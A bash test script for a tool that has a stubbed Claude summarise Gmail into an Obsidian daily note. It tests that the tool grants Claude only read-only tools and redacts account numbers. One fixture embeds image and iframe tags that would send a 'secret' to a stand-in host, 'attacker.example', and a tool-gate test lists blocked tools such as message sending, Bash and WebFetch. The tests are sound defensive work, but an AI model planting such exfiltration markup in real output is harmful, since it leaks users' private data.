#!/bin/bash
# Tests for bin/daily-brief-run with a stubbed claude.
#
# Usage: test-daily-brief-run.sh

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
RUNNER="$SCRIPT_DIR/../daily-brief-run"
GATE="$SCRIPT_DIR/daily-brief-tool-gate.sh"

# shellcheck source=bin/lib/test-helpers.sh
source "$SCRIPT_DIR/test-helpers.sh"

TESTTMP=$(mktemp -d)
trap 'rm -rf "$TESTTMP"' EXIT

STUB_BIN="$TESTTMP/stubs"
RUN_LOG="$TESTTMP/run.log"
DAY="2026-12-17"
mkdir -p "$STUB_BIN"

write_passthrough_shims "$STUB_BIN"

# The claude stub writes its arguments one per line to $CLAUDE_ARGS and counts
# its calls in $CLAUDE_ARGS.calls. Call n prints $CLAUDE_OUTPUT.n when that file
# exists and $CLAUDE_OUTPUT otherwise. It exits with $CLAUDE_EXIT.
cat >"$STUB_BIN/claude" <<'STUB'
#!/bin/bash
printf '%s\n' "$@" >"$CLAUDE_ARGS"
printf '%s\n' "${CLAUDE_CONFIG_DIR-}" >"$CLAUDE_ARGS.config-dir"
printf '%s\n' "${MCP_CONNECTION_NONBLOCKING-unset}" >"$CLAUDE_ARGS.nonblocking"
echo call >>"$CLAUDE_ARGS.calls"
out="$CLAUDE_OUTPUT.$(wc -l <"$CLAUDE_ARGS.calls" | tr -d ' ')"
[[ -f "$out" ]] || out="$CLAUDE_OUTPUT"
cat "$out"
exit "${CLAUDE_EXIT:-0}"
STUB
chmod +x "$STUB_BIN/claude"

# Builds a fake HOME with a signed-in config directory and a small vault.
fake_home() { # name
    local home="$TESTTMP/$1"
    mkdir -p "$home/.claude-max" "$home/dev/haacked/notes/Personal/life-admin" \
        "$home/dev/haacked/notes/Personal/kids" "$home/dev/haacked/notes/Personal/.obsidian"
    printf '%s\n' '{"oauthAccount": {"emailAddress": "me@example.com", "organizationName": "Example Org"}}' \
        >"$home/.claude-max/.claude.json"
    touch "$home/dev/haacked/notes/Personal/insurance.md" \
        "$home/dev/haacked/notes/Personal/kids/Cody.md" \
        "$home/dev/haacked/notes/Personal/.obsidian/workspace.md" \
        "$home/dev/haacked/notes/Personal/life-admin/Daily Brief 2026-12-16.md"
    printf '%s\n' "$home"
}

good_brief() { # date [extra line for Needs you]
    cat <<EOF
# Daily Brief $1

## Needs you

- [ ] **THIRA:** Send the cards. See [[insurance]].
${2-}

## Check this one

- Nothing today.

## Commitments

- [ ] Reply to Zach by Friday.

## Waiting on others

- Nothing today.

## FYI

- Footy on Jan 3, 2027-01-03 at 8:00 AM.
EOF
}

note_path() { # home date
    printf '%s/dev/haacked/notes/Personal/life-admin/Daily Brief %s.md\n' "$1" "$2"
}

# run_brief <home> <claude-output-file> [args...]
# Runs the worker at $DAY, 05:30 unless the caller sets RUN_HOUR.
run_brief() {
    local home="$1" output="$2"
    shift 2
    RUN_STATUS=0
    (
        unset CLAUDE_CONFIG_DIR MCP_CONNECTION_NONBLOCKING
        HOME="$home" PATH="$STUB_BIN:$PATH" \
            CLAUDE_ARGS="$TESTTMP/args" CLAUDE_OUTPUT="$output" CLAUDE_EXIT="${CLAUDE_EXIT:-0}" \
            DAILY_BRIEF_DATE="$DAY" DAILY_BRIEF_HOUR="${RUN_HOUR:-05}" DAILY_BRIEF_GMAIL_RETRY_DELAY_SECONDS=0 \
            "$RUNNER" "$@"
    ) >"$RUN_LOG" 2>&1 || RUN_STATUS=$?
}

claude_ran() { test -f "$TESTTMP/args"; }
reset_args() { rm -f "$TESTTMP/args" "$TESTTMP/args.config-dir" "$TESTTMP/args.nonblocking" "$TESTTMP/args.calls"; }
claude_calls() { wc -l <"$TESTTMP/args.calls" | tr -d ' '; }

# ── Test: a good run writes the dated note ─────────────────────────────────

home=$(fake_home good)
good_brief "$DAY" >"$TESTTMP/good.md"
reset_args
run_brief "$home" "$TESTTMP/good.md"

assert "A good run exits 0" test "$RUN_STATUS" -eq 0
assert "A good run writes today's note" test -f "$(note_path "$home" "$DAY")"
check_eq "The note holds the brief" "$(cat "$(note_path "$home" "$DAY")")" "$(good_brief "$DAY")"
check_eq "claude runs under the Max config directory" "$(cat "$TESTTMP/args.config-dir")" "$home/.claude-max"
check_eq "claude waits for the connectors before its first request" "$(cat "$TESTTMP/args.nonblocking")" 0

# ── Test: claude gets read-only Gmail tools and nothing else ───────────────

args=$(cat "$TESTTMP/args")
assert "claude runs in dontAsk mode" grep -qx -- 'dontAsk' <<<"$args"
assert_not "claude does not bypass permissions" grep -qx -- 'bypassPermissions' <<<"$args"
check_eq "claude gets no built-in tool but ToolSearch" \
    "$(grep -A1 -x -- '--tools' <<<"$args" | tail -1)" "ToolSearch"
check_eq "claude may call only the Gmail read tools" \
    "$(grep -A1 -x -- '--allowedTools' <<<"$args" | tail -1)" \
    "mcp__claude_ai_Gmail__search_threads,mcp__claude_ai_Gmail__get_thread,mcp__claude_ai_Gmail__get_message"
assert "claude saves no transcript" grep -qx -- '--no-session-persistence' <<<"$args"
assert "claude loads no settings files" grep -qx -- '--setting-sources' <<<"$args"
check_eq "claude loads no settings source" "$(grep -A1 -x -- '--setting-sources' <<<"$args" | tail -1)" ""
gate=$(grep -A1 -x -- '--settings' <<<"$args" | tail -1 | jq -r '.hooks.PreToolUse[0] | select(.matcher == "*") | .hooks[0].command')
check_eq "Every tool call goes through the tool gate with the allowed tools" "$gate" \
    "$GATE ToolSearch mcp__claude_ai_Gmail__search_threads mcp__claude_ai_Gmail__get_thread mcp__claude_ai_Gmail__get_message "
assert "The prompt names today's date" grep -q "Daily Brief $DAY" <<<"$args"
assert "The prompt lists vault notes for links" grep -q '^- insurance$' <<<"$args"
assert "The prompt lists notes in subfolders" grep -q '^- Cody$' <<<"$args"
assert_not "The prompt does not list earlier briefs" grep -q 'Daily Brief 2026-12-16' <<<"$args"
assert_not "The prompt does not list .obsidian files" grep -q '^- workspace$' <<<"$args"

# ── Test: the tool gate allows only the tools its arguments name ──────────

gate_status() { # json
    local status=0
    printf '%s' "$1" | "$GATE" ToolSearch mcp__claude_ai_Gmail__get_thread 2>/dev/null || status=$?
    printf '%s\n' "$status"
}
for tool in ToolSearch mcp__claude_ai_Gmail__get_thread; do
    check_eq "The gate allows $tool" "$(gate_status "{\"tool_name\": \"$tool\"}")" 0
done
for tool in mcp__claude_ai_Gmail__send_message mcp__claude_ai_Gmail__create_draft mcp__claude_ai_Gmail__get_thread_x mcp__claude_ai_Gmail__search_threads \
    mcp__chrome-devtools__navigate_page mcp__claude_ai_Slack__slack_send_message Bash WebFetch Write; do
    check_eq "The gate blocks $tool" "$(gate_status "{\"tool_name\": \"$tool\"}")" 2
done
check_eq "The gate blocks a call with no tool name" "$(gate_status '{}')" 2
check_eq "The gate blocks input that is not JSON" "$(gate_status 'not json')" 2
gate_no_args=0
printf '{"tool_name": "ToolSearch"}' | "$GATE" 2>/dev/null || gate_no_args=$?
check_eq "The gate with no allowed tools blocks every call" "$gate_no_args" 2

# ── Test: a second run on the same day overwrites only that day's note ────

printf 'keep me\n' >"$(note_path "$home" 2026-12-16)"
good_brief "$DAY" '- [ ] **Second run.**' >"$TESTTMP/second.md"
run_brief "$home" "$TESTTMP/second.md"

assert "A second run exits 0" test "$RUN_STATUS" -eq 0
assert "A second run replaces today's note" grep -q 'Second run' "$(note_path "$home" "$DAY")"
check_eq "A second run leaves yesterday's note alone" "$(cat "$(note_path "$home" 2026-12-16)")" "keep me"

# ── Test: text before the title is dropped ─────────────────────────────────

home=$(fake_home preamble)
{
    printf 'Here is the brief.\n\n'
    good_brief "$DAY"
} >"$TESTTMP/preamble.md"
run_brief "$home" "$TESTTMP/preamble.md"

assert "A run with a preamble exits 0" test "$RUN_STATUS" -eq 0
check_eq "The note starts at the title" "$(head -1 "$(note_path "$home" "$DAY")")" "# Daily Brief $DAY"

# ── Test: account numbers are removed and dates survive ────────────────────

home=$(fake_home redact)
good_brief "$DAY" '- [ ] Wire to account 123456789012, routing 021000021, card 4111 1111 1111 1111, IBAN GB82 WEST 1234 5698 7654 32.
- [ ] Cards 4111-1111-1111-1112 and 4111.1111.1111.1113, Amex 3782 822463 10005, account 1234-5678-9012. Call 206-555-1234 on 2026-12-18 08:00.' \
    >"$TESTTMP/numbers.md"
run_brief "$home" "$TESTTMP/numbers.md"
note=$(cat "$(note_path "$home" "$DAY")")

assert "A run with numbers exits 0" test "$RUN_STATUS" -eq 0
for number in 123456789012 021000021 '4111 1111 1111 1111' 'GB82 WEST 1234 5698 7654 32' \
    4111-1111-1111-1112 4111.1111.1111.1113 '3782 822463 10005' 1234-5678-9012; do
    assert_not "The note does not hold $number" grep -qF "$number" <<<"$note"
done
assert "The note keeps dates" grep -qF '2026-12-17' <<<"$note"
assert "The note keeps an ISO date in the body" grep -qF '2027-01-03' <<<"$note"
assert "The note keeps times" grep -qF '8:00 AM' <<<"$note"
assert "The note keeps a date followed by a time" grep -qF '2026-12-18 08:00' <<<"$note"
assert "The note keeps phone numbers" grep -qF '206-555-1234' <<<"$note"
assert "The run log warns about removed numbers" grep -q 'Removed .* number' "$RUN_LOG"

# ── Test: images and media tags are removed ────────────────────────────────

home=$(fake_home media)
good_brief "$DAY" '- [ ] Pixel ![x](https://attacker.example/?d=secret) and <img src="https://attacker.example/a"> and <IFRAME src=https://attacker.example/b></iframe>. Keep [[insurance]] and [site](https://example.com).' \
    >"$TESTTMP/media.md"
run_brief "$home" "$TESTTMP/media.md"
note=$(cat "$(note_path "$home" "$DAY")")

assert "A run with images exits 0" test "$RUN_STATUS" -eq 0
assert_not "The note holds no remote URL that Obsidian would fetch" grep -qF 'attacker.example' <<<"$note"
assert "The note keeps wiki links" grep -qF '[[insurance]]' <<<"$note"
assert "The note keeps plain links" grep -qF '[site](https://example.com)' <<<"$note"
assert "The run log warns about removed media" grep -q 'Removed .* media' "$RUN_LOG"

# ── Test: failures leave the existing note untouched ──────────────────────

home=$(fake_home failures)
printf 'previous\n' >"$(note_path "$home" "$DAY")"

CLAUDE_EXIT=1 run_brief "$home" "$TESTTMP/good.md"
assert "A claude failure exits non-zero" test "$RUN_STATUS" -ne 0
check_eq "A claude failure keeps the note" "$(cat "$(note_path "$home" "$DAY")")" "previous"

{
    good_brief "$DAY"
    printf 'BRIEF_ERROR: get_thread failed: Insufficient scope\n'
} >"$TESTTMP/error.md"
reset_args
run_brief "$home" "$TESTTMP/error.md"
assert "A reported Gmail error exits non-zero" test "$RUN_STATUS" -ne 0
check_eq "A reported Gmail error starts claude twice" "$(claude_calls)" 2
check_eq "A reported Gmail error keeps the note" "$(cat "$(note_path "$home" "$DAY")")" "previous"
assert "A reported Gmail error is logged" grep -q 'Insufficient scope' "$RUN_LOG"

cp "$TESTTMP/error.md" "$TESTTMP/retry.md.1"
good_brief "$DAY" >"$TESTTMP/retry.md"
reset_args
run_brief "$home" "$TESTTMP/retry.md"
assert "A Gmail error followed by a good run exits 0" test "$RUN_STATUS" -eq 0
check_eq "A Gmail error followed by a good run starts claude twice" "$(claude_calls)" 2
check_eq "A Gmail error followed by a good run writes the brief" "$(cat "$(note_path "$home" "$DAY")")" "$(good_brief "$DAY")"
assert "A Gmail error followed by a good run logs the retry" grep -q 'Retrying' "$RUN_LOG"
printf 'previous\n' >"$(note_path "$home" "$DAY")"

good_brief "$DAY" | grep -v '^## Waiting on others$' >"$TESTTMP/missing.md"
run_brief "$home" "$TESTTMP/missing.md"
assert "A brief with a missing section exits non-zero" test "$RUN_STATUS" -ne 0
check_eq "A brief with a missing section keeps the note" "$(cat "$(note_path "$home" "$DAY")")" "previous"

good_brief 2026-12-16 >"$TESTTMP/wrong-day.md"
run_brief "$home" "$TESTTMP/wrong-day.md"
assert "A brief titled for another day exits non-zero" test "$RUN_STATUS" -ne 0
check_eq "A brief titled for another day keeps the note" "$(cat "$(note_path "$home" "$DAY")")" "previous"

: >"$TESTTMP/empty.md"
run_brief "$home" "$TESTTMP/empty.md"
assert "An empty reply exits non-zero" test "$RUN_STATUS" -ne 0
check_eq "An empty reply keeps the note" "$(cat "$(note_path "$home" "$DAY")")" "previous"

# ── Test: a signed-out config directory stops the run ─────────────────────

home=$(fake_home signed-out)
printf '{}\n' >"$home/.claude-max/.claude.json"
reset_args
run_brief "$home" "$TESTTMP/good.md"

assert "A signed-out run exits non-zero" test "$RUN_STATUS" -ne 0
assert_not "A signed-out run does not start claude" claude_ran
assert "A signed-out run names the directory" grep -q '.claude-max' "$RUN_LOG"

# ── Test: a scheduled run skips work hours ─────────────────────────────────

home=$(fake_home window)
for hour in 08 12 17; do
    reset_args
    RUN_HOUR=$hour run_brief "$home" "$TESTTMP/good.md" --scheduled
    assert "A scheduled run at $hour:00 exits 0" test "$RUN_STATUS" -eq 0
    assert_not "A scheduled run at $hour:00 does not start claude" claude_ran
done
assert_not "Skipped scheduled runs write no note" test -f "$(note_path "$home" "$DAY")"

for hour in 05 07 18 23; do
    reset_args
    RUN_HOUR=$hour run_brief "$home" "$TESTTMP/good.md" --scheduled
    assert "A scheduled run at $hour:00 starts claude" claude_ran
done

reset_args
RUN_HOUR=12 run_brief "$home" "$TESTTMP/good.md"
assert "A manual run during work hours starts claude" claude_ran

run_brief "$home" "$TESTTMP/good.md" --bogus
assert "An unknown argument exits 64" test "$RUN_STATUS" -eq 64

print_results
